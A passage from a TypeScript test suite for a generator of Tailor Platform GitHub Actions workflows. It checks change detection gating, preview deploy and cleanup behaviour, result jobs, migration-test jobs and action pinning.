      const { content } = renderBranchWorkflow({
        ...branchBase,
        erdPreview: { namespaces: ["main"] },
      });
      const step = (parseYAML(content) as GeneratedWorkflow).jobs["tailor-erd-preview"]?.steps.find(
        (candidate) => candidate.id === "tailor-setup-base-yarn",
      );

      execFileSync("bash", ["-c", String(step?.run)], {
        cwd: path.join(workDir, ".tailor-erd-base"),
        env: {
          PATH: `${fakeBin}:/usr/bin:/bin`,
          RUNNER_OS: runnerOs,
          RUNNER_TEMP: runnerTemp,
          GITHUB_PATH: githubPath,
        },
        stdio: "pipe",
      });

      const pathDirs = fs.readFileSync(githubPath, "utf-8").trim().split("\n");
      expect(pathDirs).toEqual([path.join(runnerTemp, "tailor-corepack/shims")]);
      expect(fs.readdirSync(pathDirs[0]!).toSorted()).toEqual(["yarn", "yarnpkg"]);
    },
  );
});

describe("change detection", () => {
  type Job = { needs?: string | string[]; if?: string; steps?: Array<Record<string, unknown>> };
  type Workflow = { on: Record<string, { paths?: string[] } | null>; jobs: Record<string, Job> };
  const patternsOf = (workflow: Workflow) =>
    String(
      (workflow.jobs["tailor-changes"]?.steps?.[0]?.with as Record<string, string> | undefined)?.[
        "path-patterns"
      ],
    )
      .trim()
      .split("\n");
  const gated = (job: Job | undefined) =>
    [job?.needs].flat().includes("tailor-changes") &&
    String(job?.if).includes("needs.tailor-changes.outputs.relevant == 'true'");

  test("fails every gated job when change detection fails, so a required check blocks merging", () => {
    const branch = renderBranchWorkflow({
      ...branchBase,
      workingDirectory: "apps/a",
      erdPreview: { namespaces: ["main"] },
    });
    const preview = renderPreviewWorkflow({ ...previewBase, workingDirectory: "apps/a" });
    const branchJobs = (parseYAML(branch.content) as Workflow).jobs;
    const previewJobs = (parseYAML(preview.content) as Workflow).jobs;
    const failed = { result: "failure", relevant: "" } as const;

    expect(runsOnPullRequest(branchJobs["tailor-plan"], failed)).toBe(true);
    expect(runsOnPullRequest(previewJobs["tailor-preview-deploy"], failed)).toBe(true);
    for (const job of [
      branchJobs["tailor-plan"],
      branchJobs["tailor-deploy"],
      branchJobs["tailor-erd-preview-matrix"],
      previewJobs["tailor-preview-deploy"],
    ]) {
      expect(job?.steps?.[0]).toMatchObject({
        id: "tailor-changes-guard",
        if: "needs.tailor-changes.result != 'success'",
        run: expect.stringContaining("exit 1"),
      });
    }
    expect(branch.generatedIds).toEqual(
      expect.arrayContaining([
        "tailor-plan/tailor-changes-guard",
        "tailor-deploy/tailor-changes-guard",
        "tailor-erd-preview-matrix/tailor-changes-guard",
      ]),
    );
    expect(preview.generatedIds).toContain("tailor-preview-deploy/tailor-changes-guard");
  });

  test("skips the plan only when change detection succeeded and found nothing relevant", () => {
    const { jobs } = parseYAML(
      renderBranchWorkflow({ ...branchBase, workingDirectory: "apps/a" }).content,
    ) as Workflow;

    expect(runsOnPullRequest(jobs["tailor-plan"], { result: "success", relevant: "false" })).toBe(
      false,
    );
    expect(runsOnPullRequest(jobs["tailor-plan"], { result: "success", relevant: "true" })).toBe(
      true,
    );
    expect(runsOnPullRequest(jobs["tailor-plan"], { result: "cancelled", relevant: "" })).toBe(
      false,
    );
  });

  test("starts the workflow on every change so its checks can be required", () => {
    const workflow = parseYAML(
      renderBranchWorkflow({ ...branchBase, apps: [{ dir: "apps/a" }, { dir: "apps/b" }] }).content,
    ) as Workflow;

    expect(workflow.on.pull_request?.paths).toBeUndefined();
    expect(workflow.on.push?.paths).toBeUndefined();
  });

  test("detects changes under every app directory, to the workflow file itself, and to the additional paths, in order", () => {
    const workflow = parseYAML(
      renderBranchWorkflow({
        ...branchBase,
        apps: [{ dir: "apps/a" }, { dir: "apps/b" }],
        extraPaths: ["modules/**", "!apps/a/**/*.md"],
      }).content,
    ) as Workflow;

    expect(patternsOf(workflow)).toEqual([
      "apps/a/**",
      "apps/b/**",
      ".github/workflows/tailor-my-app.yml",
      "modules/**",
      "!apps/a/**/*.md",
    ]);
  });

  test("runs the jobs when only the branch workflow file changes", () => {
    const workflow = parseYAML(
      renderBranchWorkflow({ ...branchBase, workingDirectory: "apps/a" }).content,
    ) as Workflow;

    expect(patternsOf(workflow)).toContain(".github/workflows/tailor-my-app.yml");
  });

  test("places the workflow file before the additional paths, so a later exclusion can drop it", () => {
    const workflow = parseYAML(
      renderBranchWorkflow({
        ...branchBase,
        workingDirectory: "apps/a",
        extraPaths: ["!.github/workflows/tailor-my-app.yml"],
      }).content,
    ) as Workflow;

    expect(patternsOf(workflow)).toEqual([
      "apps/a/**",
      ".github/workflows/tailor-my-app.yml",
      "!.github/workflows/tailor-my-app.yml",
    ]);
  });

  test("keeps an additional path that re-includes the workflow file after excluding it", () => {
    const workflow = parseYAML(
      renderBranchWorkflow({
        ...branchBase,
        workingDirectory: "apps/a",
        extraPaths: ["!.github/workflows/tailor-my-app.yml", ".github/workflows/tailor-my-app.yml"],
      }).content,
    ) as Workflow;

    expect(patternsOf(workflow)).toEqual([
      "apps/a/**",
      ".github/workflows/tailor-my-app.yml",
      "!.github/workflows/tailor-my-app.yml",
      ".github/workflows/tailor-my-app.yml",
    ]);
  });

  test("skips the plan, deploy, and ERD preview jobs of a branch workflow when nothing relevant changed", () => {
    const { content, generatedIds } = renderBranchWorkflow({
      ...branchBase,
      workingDirectory: "apps/a",
      erdPreview: { namespaces: ["main"] },
    });
    const { jobs } = parseYAML(content) as Workflow;

    expect(gated(jobs["tailor-plan"])).toBe(true);
    expect(gated(jobs["tailor-deploy"])).toBe(true);
    expect(gated(jobs["tailor-erd-preview-matrix"])).toBe(true);
    expect(generatedIds).toEqual(
      expect.arrayContaining(["tailor-changes", "tailor-changes/tailor-changes"]),
    );
  });

  test("skips the preview deploy when nothing relevant changed", () => {
    const { jobs } = parseYAML(
      renderPreviewWorkflow({ ...previewBase, workingDirectory: "apps/a" }).content,
    ) as Workflow;

    expect(gated(jobs["tailor-preview-deploy"])).toBe(true);
  });

  test("runs the preview deploy when only the preview workflow file changes", () => {
    const workflow = parseYAML(
      renderPreviewWorkflow({
        ...previewBase,
        workingDirectory: "apps/a",
        extraPaths: ["modules/**"],
      }).content,
    ) as Workflow;

    expect(patternsOf(workflow)).toEqual([
      "apps/a/**",
      ".github/workflows/tailor-my-app-preview.yml",
      "modules/**",
    ]);
  });

  test("generates no change detection for an app at the repository root", () => {
    const { content, generatedIds } = renderBranchWorkflow(branchBase);
    const { jobs } = parseYAML(content) as Workflow;

    expect(jobs["tailor-changes"]).toBeUndefined();
    expect(jobs["tailor-plan"]?.needs).toBeUndefined();
    expect(jobs["tailor-plan"]?.steps?.[0]?.id).toBe("tailor-checkout");
    expect(generatedIds).not.toContain("tailor-changes");
  });
});

describe("multi-directory tag workflow", () => {
  test("plans and deploys all configs in one run, checking each app directory", () => {
    const { content, generatedIds } = renderTagWorkflow({
      ...tagBase,
      apps: [{ dir: "apps/erp/backend", migrationDriftCheck: true }, { dir: "apps/users/backend" }],
    });
    const workflow = parseYAML(content) as GeneratedWorkflow;
    const configEnv = (job: string, id: string) =>
      workflow.jobs[job]?.steps.find((step) => step.id === id)?.env;

    expect(configEnv("tailor-plan", "tailor-plan")).toEqual({
      TAILOR_CONFIG_PATH: "apps/erp/backend/tailor.config.ts,apps/users/backend/tailor.config.ts",
    });
    expect(configEnv("tailor-deploy", "tailor-apply")).toEqual({
      TAILOR_CONFIG_PATH: "apps/erp/backend/tailor.config.ts,apps/users/backend/tailor.config.ts",
      TAILOR_DEPLOY_LOCK_WAIT_TIMEOUT: "5m",
    });
    expect(generatedIds).toEqual(
      expect.arrayContaining([
        "tailor-plan/tailor-generate-check-apps-erp-backend",
        "tailor-plan/tailor-generate-check-apps-users-backend",
        "tailor-plan/tailor-migration-drift-check-apps-erp-backend",
      ]),
    );
    expect(generatedIds).not.toContain("tailor-plan/tailor-generate-check");
  });
});

describe("multi-directory preview workflow", () => {
  test("deploys all configs to the per-PR workspace in one run, checking each app directory", () => {
    const { content, generatedIds } = renderPreviewWorkflow({
      workspaceName: "my-app",
      branch: "main",
      environment: "my-app",
      packageManager: "pnpm",
      region: "us-west",
      apps: [{ dir: "apps/erp/backend" }, { dir: "apps/users/backend" }],
    });
    const deploy = (parseYAML(content) as GeneratedWorkflow).jobs[
      "tailor-preview-deploy"
    ]?.steps.find((step) => step.id === "tailor-preview-deploy");

    expect(deploy?.env).toEqual({
      TAILOR_CONFIG_PATH: "apps/erp/backend/tailor.config.ts,apps/users/backend/tailor.config.ts",
      TAILOR_DEPLOY_LOCK_WAIT_TIMEOUT: "5m",
    });
    expect(deploy?.with).not.toHaveProperty("working-directory");
    expect(generatedIds).toEqual(
      expect.arrayContaining([
        "tailor-preview-deploy/tailor-generate-check-apps-erp-backend",
        "tailor-preview-deploy/tailor-generate-check-apps-users-backend",
      ]),
    );
    expect(generatedIds).not.toContain("tailor-preview-deploy/tailor-generate-check");
  });
});

describe("renderTagWorkflow", () => {
  test("no guard: no tag-guard job, no needs/if on plan, parses", () => {
    const { content, generatedIds } = renderTagWorkflow(tagBase);
    expect(content).not.toMatch(NO_MARKER);
    expect(content).toContain('tags: ["v*"]');
    expect(content).not.toContain("tailor-tag-guard");
    expect(content).not.toContain("needs: tailor-tag-guard");
    expect(generatedIds).not.toContain("tailor-tag-guard");
    const parsed = parseYAML(content) as { jobs: Record<string, unknown> };
    expect(Object.keys(parsed.jobs)).toEqual(["tailor-plan", "tailor-deploy"]);
  });

  test("with guard: emits guard job gated by branch reachability", () => {
    const { content, generatedIds } = renderTagWorkflow({ ...tagBase, branch: "main" });
    expect(content).not.toMatch(NO_MARKER);
    expect(content).toContain("tailor-tag-guard:");
    expect(content).toContain("uses: tailor-platform/actions/tag-guard@");
    expect(content).toContain('target-branch: "main"');
    expect(content).toContain("needs: tailor-tag-guard");
    expect(content).toContain("needs.tailor-tag-guard.outputs.on-branch == 'true'");
    expect(generatedIds).toContain("tailor-tag-guard");
    const parsed = parseYAML(content) as { jobs: Record<string, unknown> };
    expect(Object.keys(parsed.jobs)).toEqual(["tailor-tag-guard", "tailor-plan", "tailor-deploy"]);
  });

  test("plan job omits github-token (step summary only)", () => {
    const { content } = renderTagWorkflow(tagBase);
    expect(content).not.toContain("github-token:");
  });

  test("custom tag pattern", () => {
    expect(renderTagWorkflow({ ...tagBase, tagPattern: "release-*" }).content).toContain(
      'tags: ["release-*"]',
    );
  });
});

describe("deploy job outputs", () => {
  test.each([
    ["branch", () => renderBranchWorkflow(branchBase).content],
    ["tag", () => renderTagWorkflow(tagBase).content],
  ] as const)(
    "%s workflow's deploy job exposes the workspace id and application URL maps to user jobs",
    (_kind, render) => {
      const workflow = parseYAML(render()) as {
        jobs: Record<string, { outputs?: Record<string, string> }>;
      };

      expect(workflow.jobs["tailor-deploy"]?.outputs).toEqual({
        "workspace-id": "${{ steps.tailor-apply.outputs.workspace-id }}",
        "app-url": "${{ steps.tailor-apply.outputs.app-url }}",
        "app-urls": "${{ steps.tailor-apply.outputs.app-urls }}",
        "console-urls": "${{ steps.tailor-apply.outputs.console-urls }}",
      });
    },
  );
});

describe("renderPreviewWorkflow", () => {
  test.each([
    { scope: "single-directory", apps: undefined },
    { scope: "multi-directory", apps: [{ dir: "apps/core" }, { dir: "apps/portal" }] },
  ])("passes application URL maps to the preview comment ($scope)", ({ apps }) => {
    const workflow = parseYAML(
      renderPreviewWorkflow({ ...previewBase, apps }).content,
    ) as GeneratedWorkflow;
    const comment = workflow.jobs["tailor-preview-deploy"]?.steps.find(
      (step) => step.id === "tailor-preview-comment",
    );

    expect(comment?.with).toMatchObject({
      "app-url": "${{ steps.tailor-preview-deploy.outputs.app-url }}",
      "app-urls": "${{ steps.tailor-preview-deploy.outputs.app-urls }}",
      "console-urls": "${{ steps.tailor-preview-deploy.outputs.console-urls }}",
    });
    expect(comment?.with).not.toHaveProperty("pr-artifact");
    expect(comment?.with).not.toHaveProperty("sticky");
    expect(comment?.with).not.toHaveProperty("deploy-result");
  });

  test("deploy job exposes the preview workspace id, name, and application URL maps to user jobs", () => {
    const { content } = renderPreviewWorkflow({
      workspaceName: "my-app",
      branch: "main",
      environment: "my-app",
      packageManager: "pnpm",
      region: "us-west",
    });
    const workflow = parseYAML(content) as {
      jobs: Record<string, { outputs?: Record<string, string> }>;
    };

    expect(workflow.jobs["tailor-preview-deploy"]?.outputs).toEqual({
      "workspace-id": "${{ steps.tailor-preview-deploy.outputs.workspace-id }}",
      "workspace-name": "${{ steps.tailor-preview-deploy.outputs.workspace-name }}",
      "app-url": "${{ steps.tailor-preview-deploy.outputs.app-url }}",
      "app-urls": "${{ steps.tailor-preview-deploy.outputs.app-urls }}",
      "console-urls": "${{ steps.tailor-preview-deploy.outputs.console-urls }}",
    });
  });

  describe("preview workspace expiry", () => {
    const { content } = renderPreviewWorkflow({
      workspaceName: "my-app",
      branch: "main",
      environment: "my-app",
      packageManager: "pnpm",
      region: "us-west",
    });
    const { jobs } = parseYAML(content) as {
      jobs: Record<string, { steps: { id?: string; with?: Record<string, string> }[] }>;
    };
    const withOf = (job: string, step: string) =>
      jobs[job]?.steps.find((s) => s.id === step)?.with ?? {};

    test("deploy records an expiry that a push to the pull request restarts", () => {
      expect(withOf("tailor-preview-deploy", "tailor-preview-deploy")["ttl"]).toBe("7d");
    });
  });

  test.each([undefined, "ready", "label"] as const)(
    "leaves deleting the workspace to the cleanup workflow (require: %s)",
    (require) => {
      const { content, generatedIds } = renderPreviewWorkflow({
        workspaceName: "my-app",
        branch: "main",
        environment: "my-app",
        packageManager: "pnpm",
        region: "us-west",
        require,
      });
      const workflow = parseYAML(content) as {
        on: { pull_request: { types: string[] } };
        jobs: Record<string, unknown>;
      };

      expect(workflow.on.pull_request.types).not.toContain("closed");
      expect(Object.keys(workflow.jobs)).not.toContain("tailor-preview-cleanup");
      expect(generatedIds.filter((id) => id.startsWith("tailor-preview-cleanup"))).toEqual([]);
    },
  );

  test.each([undefined, "ready", "label"] as const)(
    "skips the deploy for an event on a closed pull request (require: %s)",
    (require) => {
      const { content } = renderPreviewWorkflow({
        ...previewBase,
        workingDirectory: "apps/a",
        require,
      });
      const deploy = (parseYAML(content) as GeneratedWorkflow).jobs["tailor-preview-deploy"];
      const deploysWhen = (state: "open" | "closed") =>
        runsOnPullRequest(
          deploy,
          { result: "success", relevant: "true" },
          { state, labels: ["tailor:preview"] },
        );

      expect(deploysWhen("open")).toBe(true);
      expect(deploysWhen("closed")).toBe(false);
    },
  );

  test.each([undefined, "ready", "label"] as const)(
    "cancels a superseded run as a whole, except from an event on a closed pull request (require: %s)",
    (require) => {
      const { content } = renderPreviewWorkflow({
        workspaceName: "my-app",
        branch: "main",
        environment: "my-app",
        packageManager: "pnpm",
        region: "us-west",
        require,
      });
      const workflow = parseYAML(content) as {
        concurrency?: { group?: string; "cancel-in-progress"?: boolean };
        jobs: Record<string, Record<string, unknown>>;
      };
      const groupOn = (action: string, state: "open" | "closed") =>
        expandExpressions(String(workflow.concurrency?.group), {
          run_id: 9001,
          event: { action, pull_request: { number: 42, state } },
        });

      expect(workflow.concurrency?.["cancel-in-progress"]).toBe(true);
      expect(groupOn("synchronize", "open")).toBe("tailor-preview-my-app-pr-42");
      expect(groupOn("reopened", "open")).toBe("tailor-preview-my-app-pr-42");
      expect(groupOn("labeled", "closed")).toBe("tailor-preview-my-app-run-9001");
      for (const job of Object.values(workflow.jobs)) {
        expect(job).not.toHaveProperty("concurrency");
      }
    },
  );
});

describe("renderPreviewCleanupWorkflow", () => {
  type Step = { id?: string; with?: Record<string, unknown> };
  type Workflow = {
    on: Record<string, unknown>;
    concurrency?: { group?: string; "cancel-in-progress"?: boolean };
    jobs: Record<string, { if?: string; needs?: unknown; steps: Step[] }>;
  };
  const cleanupOf = (params: { workingDirectory?: string; apps?: RenderApp[] } = {}) =>
    parseYAML(renderPreviewCleanupWorkflow({ ...previewBase, ...params }).content) as Workflow;
  const stepOf = (workflow: Workflow, job: string, step: string) =>
    workflow.jobs[job]?.steps.find((s) => s.id === step);

  test("starts on pull_request_target, which closing a pull request with merge conflicts still triggers", () => {
    expect(cleanupOf().on).toEqual({
      pull_request_target: { branches: ["main"], types: ["closed"] },
    });
  });

  test("checks out the default branch's code, never the pull request's", () => {
    const { content } = renderPreviewCleanupWorkflow(previewBase);

    expect(stepOf(cleanupOf(), "tailor-preview-cleanup", "tailor-checkout")?.with).toEqual({
      "persist-credentials": false,
    });
    expect(content).not.toContain("pull_request.head.sha");
    expect(content).not.toContain("pull_request.head.ref");
  });

  test("skips pull requests from forks, which never get a preview", () => {
    const condition = String(cleanupOf().jobs["tailor-preview-cleanup"]?.if);
    const runsFor = (headRepository: string) =>
      expandExpressions(condition, {
        repository: "acme/app",
        event: { pull_request: { head: { repo: { full_name: headRepository } } } },
      });

    expect(runsFor("acme/app")).toBe("true");
    expect(runsFor("someone/app")).toBe("false");
  });

  test("cancels the preview run in progress for the pull request it closes", () => {
    const cleanup = cleanupOf();
    const preview = parseYAML(renderPreviewWorkflow(previewBase).content) as Workflow;
    const pullRequest = { number: 42 };

    expect(cleanup.concurrency?.["cancel-in-progress"]).toBe(true);
    expect(
      expandExpressions(String(cleanup.concurrency?.group), {
        run_id: 9002,
        event: { action: "closed", pull_request: { ...pullRequest, state: "closed" } },
      }),
    ).toBe(
      expandExpressions(String(preview.concurrency?.group), {
        run_id: 9001,
        event: { action: "synchronize", pull_request: { ...pullRequest, state: "open" } },
      }),
    );
  });

  test("prunes expired previews from the location the deploy creates them in", () => {
    const preview = parseYAML(renderPreviewWorkflow(previewBase).content) as Workflow;
    const deploy = stepOf(preview, "tailor-preview-deploy", "tailor-preview-deploy")?.with ?? {};
    const cleanup = stepOf(cleanupOf(), "tailor-preview-cleanup", "tailor-preview-cleanup")?.with;

    expect(cleanup).toMatchObject({
      "workspace-name-prefix": "my-app",
      "prune-expired": "true",
      "organization-id": deploy["organization-id"],
      "folder-id": deploy["folder-id"],
    });
  });

  test("always cleans up, whatever the pull request changed, from the app directory", () => {
    const workflow = cleanupOf({ workingDirectory: "apps/a" });
    const multi = cleanupOf({ apps: [{ dir: "apps/a" }, { dir: "apps/b" }] });

    expect(Object.keys(workflow.jobs)).toEqual(["tailor-preview-cleanup"]);
    expect(workflow.jobs["tailor-preview-cleanup"]?.needs).toBeUndefined();
    expect(
      stepOf(workflow, "tailor-preview-cleanup", "tailor-preview-cleanup")?.with,
    ).toMatchObject({ "working-directory": "apps/a" });
    expect(
      stepOf(multi, "tailor-preview-cleanup", "tailor-preview-cleanup")?.with,
    ).not.toHaveProperty("working-directory");
  });
});

describe("workflow result job", () => {
  type Job = {
    name?: string;
    needs?: string[];
    if?: string;
    permissions?: Record<string, string>;
    steps?: Array<Record<string, unknown>>;
  };
  const jobsOf = (content: string) => (parseYAML(content) as { jobs: Record<string, Job> }).jobs;
  const variants = [
    ["branch", renderBranchWorkflow(branchBase), "tailor-result", ["tailor-plan", "tailor-deploy"]],
    [
      "branch with change detection and ERD preview",
      renderBranchWorkflow({
        ...branchBase,
        workingDirectory: "apps/a",
        erdPreview: { namespaces: ["main"] },
      }),
      "tailor-result",
      [
        "tailor-changes",
        "tailor-plan",
        "tailor-erd-preview-matrix",
        "tailor-erd-preview",
        "tailor-erd-preview-comment",
        "tailor-deploy",
      ],
    ],
    [
      "preview",
      renderPreviewWorkflow(previewBase),
      "tailor-preview-result",
      ["tailor-preview-deploy"],
    ],
    [
      "preview with change detection",
      renderPreviewWorkflow({ ...previewBase, workingDirectory: "apps/a" }),
      "tailor-preview-result",
      ["tailor-changes", "tailor-preview-deploy"],
    ],
  ] as const;

  test.each(variants)(
    "%s workflow ends with a result job that always runs after every other managed job",
    (_name, render, resultJob, needs) => {
      const jobs = jobsOf(render.content);

      expect(Object.keys(jobs).at(-1)).toBe(resultJob);
      expect(jobs[resultJob]).toMatchObject({ needs, if: "always()", permissions: {} });
      expect(render.generatedIds).toEqual(
        expect.arrayContaining([resultJob, `${resultJob}/${resultJob}`]),
      );
    },
  );

  test("names the check after the workspace so several workflows can each be required", () => {
    expect(jobsOf(renderBranchWorkflow(branchBase).content)["tailor-result"]?.name).toBe(
      "tailor-result (my-app)",
    );
    expect(jobsOf(renderPreviewWorkflow(previewBase).content)["tailor-preview-result"]?.name).toBe(
      "tailor-preview-result (my-app)",
    );
  });

  // Evaluates the result step's `if:`, mapping the GitHub expression syntax it
  // uses onto JavaScript; the step fails the job whenever it runs.
  const failsOn = (results: readonly string[]) =>
    variants.map(([, render, resultJob]) => {
      const step = jobsOf(render.content)[resultJob]?.steps?.[0];
      expect(step?.run).toContain("exit 1");
      return Boolean(
        vm.runInNewContext(String(step?.if).replaceAll("needs.*.result", "results"), {
          always: () => true,
          contains: (values: readonly string[], value: string) => values.includes(value),
          results,
        }),
      );
    });

  test.each([
    [["success", "success"], false],
    [["success", "skipped"], false],
    [["skipped", "skipped"], false],
    [["success", "failure"], true],
    [["skipped", "cancelled"], true],
  ] as const)("fails when the needed jobs end in %j: %s", (results, fails) => {
    expect(failsOn(results)).toEqual(variants.map(() => fails));
  });

  test("is not mentioned in a tag workflow, which has none", () => {
    expect(renderTagWorkflow(tagBase).content).not.toMatch(/tailor-(preview-)?result/);
  });

  test("checks the results even when the workflow run is cancelled", () => {
    for (const [, render, resultJob] of variants) {
      expect(jobsOf(render.content)[resultJob]?.steps?.[0]?.if).toMatch(/^always\(\) && /);
    }
  });
});

type WorkflowJob = {
  name?: string;
  if?: string;
  environment?: string;
  "timeout-minutes"?: number;
  permissions?: Record<string, string>;
  concurrency?: { group: string; "cancel-in-progress": boolean };
  steps: { id?: string; if?: string; env?: Record<string, string>; run?: string }[];
};
type Workflow = {
  on: { pull_request: { types?: string[] } };
  jobs: Record<string, WorkflowJob>;
};

describe("renderBranchWorkflow migration test job", () => {
  const migrationTest = { label: "tailor:migration-test" };
  const render = (overrides: Partial<RenderBranchParams> = {}) => {
    const { content, generatedIds } = renderBranchWorkflow({
      ...branchBase,
      migrationDriftCheck: true,
      migrationTest,
      ...overrides,
    });
    return { content, generatedIds, workflow: parseYAML(content) as Workflow };
  };

  test("renders no migration test job and keeps the default pull_request types when disabled", () => {
    const { content, generatedIds } = renderBranchWorkflow({
      ...branchBase,
      migrationDriftCheck: true,
    });
    const workflow = parseYAML(content) as Workflow;

    expect(workflow.jobs["tailor-migration-test"]).toBeUndefined();
    expect(workflow.on.pull_request.types).toBeUndefined();
    expect(generatedIds.some((id) => id.startsWith("tailor-migration-test"))).toBe(false);
    expect(content).not.toMatch(NO_MARKER);
  });

  test("leaves no unreplaced marker in the rendered workflow", () => {
    const { content } = render({ workingDirectory: "apps/backend" });

    expect(content).not.toMatch(NO_MARKER);
  });

  test("adds the labeled event to the pull_request types", () => {
    const { workflow } = render();

    expect(workflow.on.pull_request.types).toEqual([
      "opened",
      "synchronize",
      "reopened",
      "labeled",
    ]);
  });

  test("runs only when the configured label is added to a same-repository pull request", () => {
    const { workflow } = render();
    const job = workflow.jobs["tailor-migration-test"]!;

    expect(job.if).toBe(
      [
        "github.event_name == 'pull_request' &&",
        "github.event.action == 'labeled' &&",
        "github.event.label.name == 'tailor:migration-test' &&",
        "github.event.pull_request.head.repo.full_name == github.repository",
      ].join("\n"),
    );
  });

  test("keeps plan and ERD jobs from re-running when any label is added", () => {
    const { workflow } = render({ erdPreview: { namespaces: ["main"] } });

    expect(workflow.jobs["tailor-plan"]?.if).toContain("github.event.action != 'labeled'");
    expect(workflow.jobs["tailor-erd-preview-matrix"]?.if).toContain(
      "github.event.action != 'labeled'",
    );
  });

  test("publishes label events under a check name the required result check never shares", () => {
    const labelRun = render().workflow.jobs["tailor-result"]!;
    const plain = renderBranchWorkflow(branchBase).content;

    expect(labelRun.name).toBe(
      "${{ github.event.action == 'labeled' && 'tailor-result (my-app) [label]' || 'tailor-result (my-app)' }}",
    );
    expect((parseYAML(plain) as Workflow).jobs["tailor-result"]).toMatchObject({
      name: "tailor-result (my-app)",
    });
  });

  test("uses the plan environment and its workspace variable by default", () => {
    const { workflow } = render();
    const job = workflow.jobs["tailor-migration-test"]!;
    const run = job.steps.find((step) => step.id === "tailor-migration-test");

    expect(job.environment).toBe("my-app");
    expect(run?.env?.TAILOR_PLATFORM_WORKSPACE_ID).toBe("${{ vars.TAILOR_PLATFORM_WORKSPACE_ID }}");
  });

  test("renders a dedicated environment name that YAML would read as a boolean as a string", () => {
    const { workflow } = render({ migrationTest: { ...migrationTest, environment: "true" } });

    expect(workflow.jobs["tailor-migration-test"]?.environment).toBe("true");
  });

  test("uses a dedicated environment and its source workspace variable when given", () => {
    const { workflow } = render({
      migrationTest: { ...migrationTest, environment: "prod-readonly" },
    });
    const job = workflow.jobs["tailor-migration-test"]!;
    const run = job.steps.find((step) => step.id === "tailor-migration-test");

    expect(job.environment).toBe("prod-readonly");
    expect(run?.env?.TAILOR_PLATFORM_WORKSPACE_ID).toBe(
      "${{ vars.TAILOR_PLATFORM_MIGRATION_TEST_SOURCE_WORKSPACE_ID }}",
    );
  });

  test("runs migration test on cloned data with a clone timeout, under a job time limit", () => {
    const { workflow } = render();
    const job = workflow.jobs["tailor-migration-test"]!;
    const run = job.steps.find((step) => step.id === "tailor-migration-test");

    expect(run?.run).toContain(
      "pnpm exec tailor tailordb migration test --data clone --yes --clone-timeout 30m --json",
    );
    expect(job["timeout-minutes"]).toBe(60);
  });

  test("signs in with the machine user only in the login step", () => {
    const { workflow } = render();
    const steps = workflow.jobs["tailor-migration-test"]!.steps;
    const login = steps.find((step) => step.id === "tailor-migration-test-login");

    expect(login?.run).toContain("pnpm exec tailor login --machine-user");
    expect(login?.env).toEqual({
      TAILOR_PLATFORM_MACHINE_USER_CLIENT_ID:
        "${{ vars.TAILOR_PLATFORM_MACHINE_USER_CLIENT_ID || secrets.TAILOR_PLATFORM_MACHINE_USER_CLIENT_ID }}",
      TAILOR_PLATFORM_MACHINE_USER_CLIENT_SECRET:
        "${{ secrets.TAILOR_PLATFORM_MACHINE_USER_CLIENT_SECRET }}",
    });
    expect(
      steps
        .filter((step) => step !== login && step.env?.TAILOR_PLATFORM_MACHINE_USER_CLIENT_SECRET)
        .map((step) => [step.id, step.env?.TAILOR_PLATFORM_MACHINE_USER_CLIENT_SECRET]),
    ).toEqual([
      ["tailor-env-check", "${{ secrets.TAILOR_PLATFORM_MACHINE_USER_CLIENT_SECRET != '' }}"],
    ]);
  });

  test("always removes the label as the last step, with minimal permissions", () => {
    const { workflow } = render();
    const job = workflow.jobs["tailor-migration-test"]!;
    const last = job.steps.at(-1)!;

    expect(last.id).toBe("tailor-migration-test-unlabel");
    expect(last.if).toBe("always()");
    expect(last.env?.LABEL).toBe("tailor:migration-test");
    expect(last.run).toContain("DELETE");
    expect(job.permissions).toEqual({ contents: "read", "pull-requests": "write" });
  });

  test("bounds the migration test step below the job limit so the label is still removed", () => {
    const { workflow } = render();
    const job = workflow.jobs["tailor-migration-test"]!;
    const run = job.steps.find((step) => step.id === "tailor-migration-test") as {
      "timeout-minutes"?: number;
    };

    expect(run["timeout-minutes"]).toBe(50);
    expect(run["timeout-minutes"]).toBeLessThan(job["timeout-minutes"]!);
  });

  test("never cancels a running migration test for the same pull request", () => {
    const { workflow } = render();

    expect(workflow.jobs["tailor-migration-test"]?.concurrency).toEqual({
      group: "tailor-migration-test-my-app-${{ github.event.pull_request.number }}",
      "cancel-in-progress": false,
    });
  });

  test("keeps a label that looks like a template placeholder literal", () => {
    const { workflow } = render({ migrationTest: { label: "test __WORKSPACE_NAME__" } });

    expect(workflow.jobs["tailor-migration-test"]?.if).toContain(
      "github.event.label.name == 'test __WORKSPACE_NAME__'",
    );
  });

  test("keeps a dedicated environment that looks like a template placeholder literal", () => {
    const { workflow } = render({
      migrationTest: { label: "tailor:migration-test", environment: "__WORKSPACE_NAME__" },
    });

    expect(workflow.jobs["tailor-migration-test"]?.environment).toBe("__WORKSPACE_NAME__");
  });

  test("keeps a label that looks like a migration test placeholder literal", () => {
    const { workflow } = render({
      migrationTest: { label: "test __MIGRATION_TEST_ENVIRONMENT__" },
    });

    expect(workflow.jobs["tailor-migration-test"]?.if).toContain(
      "github.event.label.name == 'test __MIGRATION_TEST_ENVIRONMENT__'",
    );
  });

  test("keeps a dedicated environment that looks like a migration test placeholder literal", () => {
    const { workflow } = render({
      migrationTest: {
        label: "tailor:migration-test",
        environment: "__MIGRATION_TEST_SOURCE_VARIABLE__",
      },
    });

    expect(workflow.jobs["tailor-migration-test"]?.environment).toBe(
      "__MIGRATION_TEST_SOURCE_VARIABLE__",
    );
  });

  test("removes the label through the server the workflow runs on", () => {
    const { workflow } = render();
    const unlabel = workflow.jobs["tailor-migration-test"]!.steps.find(
      (step) => step.id === "tailor-migration-test-unlabel",
    );

    expect(unlabel?.env?.GH_ENTERPRISE_TOKEN).toBe("${{ github.token }}");
    expect(unlabel?.run).toContain('export GH_HOST="${GITHUB_SERVER_URL#*://}"');
  });

  test("records the job and its steps as managed ids", () => {
    const { generatedIds } = render();

    expect(generatedIds).toEqual(
      expect.arrayContaining([
        "tailor-migration-test",
        "tailor-migration-test/tailor-checkout",
        "tailor-migration-test/tailor-setup",
        "tailor-migration-test/tailor-install",
        "tailor-migration-test/tailor-migration-test-login",
        "tailor-migration-test/tailor-migration-test",
        "tailor-migration-test/tailor-migration-test-unlabel",
      ]),
    );
  });

  test("runs the CLI steps in the working directory", () => {
    const { workflow } = render({ workingDirectory: "apps/backend" });
    const run = workflow.jobs["tailor-migration-test"]!.steps.find(
      (step) => step.id === "tailor-migration-test",
    ) as { "working-directory"?: string };

    expect(run["working-directory"]).toBe("apps/backend");
  });
});

describe("Tailor Platform action pins", () => {
  test("pins every generated Tailor Platform action to the release pin", () => {
    expect(ACTIONS_SHA).toMatch(/^[0-9a-f]{40}$/);
